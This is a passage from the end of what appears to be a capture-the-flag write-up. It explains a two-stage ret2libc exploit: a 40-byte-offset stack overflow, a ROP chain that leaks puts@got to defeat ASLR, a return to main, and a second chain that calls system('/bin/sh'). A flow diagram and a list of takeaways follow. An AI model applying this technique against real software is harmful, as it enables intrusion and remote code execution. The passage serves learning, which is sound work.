The first-stage chain only leaks a libc address; it does not, by itself, get a shell. Returning control to `main()` re-enters the same `fgets()` call site, giving the exploit a **second** chance to send input over the exact same connection — with the libc base now known, so the second payload can target real, no-longer-randomized addresses. Without this return, a fresh connection and a fresh (unknown) libc base would be needed for every stage, which is unnecessary extra complexity for what is otherwise a single TCP session.

---

## 17. Final Exploitation Flow

```text
                 +----------------------------+
                 |       Vulnerable main      |
                 |  char buffer[32]           |
                 |  fgets(buffer, 0x60, ...)  |
                 +--------------+-------------+
                                |
                                v
                 +----------------------------+
                 |     Stack buffer overflow  |
                 |        offset = 40         |
                 +--------------+-------------+
                                |
                                v
                 +----------------------------+
                 |         ROP stage 1        |
                 |      pop rdi ; ret         |
                 |      RDI = puts@got        |
                 |      call puts@plt         |
                 +--------------+-------------+
                                |
                                v
                 +----------------------------+
                 |         libc leak          |
                 |       puts() address       |
                 +--------------+-------------+
                                |
                                v
                 +----------------------------+
                 |     Calculate libc base    |
                 |   leak - puts offset       |
                 +--------------+-------------+
                                |
                                v
                 +----------------------------+
                 |       Return to main       |
                 |     Read second input      |
                 +--------------+-------------+
                                |
                                v
                 +----------------------------+
                 |         ROP stage 2        |
                 |      pop rdi ; ret         |
                 |      RDI = "/bin/sh"       |
                 |      call system()         |
                 +--------------+-------------+
                                |
                                v
                 +----------------------------+
                 |      Interactive shell     |
                 |       Read the flag        |
                 +----------------------------+
```

### Key takeaways

- Always inspect the ELF (`file`, `readelf`, `checksec`) before writing a single line of exploit code.
- Reading the disassembly, not guessing, is what proves both the vulnerability and the exact stack offset.
- A solid grasp of the System V AMD64 calling convention is what makes building a function-call ROP chain mechanical rather than trial-and-error.
- PLT/GOT internals matter: a GOT leak is one of the most common, reliable ways to defeat library ASLR when a write-what-where primitive isn't available or needed.
- A libc leak is only as useful as the offsets paired with it — always confirm the supplied libc matches the remote target (the page-alignment check is a fast, cheap sanity test).
- Gadgets don't have to start where a linear disassembly says an instruction starts; x86(-64)'s variable-length encoding means useful gadgets can begin mid-instruction.
- Stack alignment is not optional on x86-64 — an extra `ret` is a small price for a ROP chain that actually survives a call into libc.
- Returning to a stable, re-enterable function such as `main` is a clean way to stage a multi-part exploit over a single connection.

**Final result:** the 32-byte stack buffer overflow was converted into a two-stage ROP chain; a libc address was disclosed through `puts@got`, and `system("/bin/sh")` was executed using offsets computed from the supplied glibc 2.31. The exploit worked identically, byte-for-byte, locally and against the TLS-enabled remote challenge service.
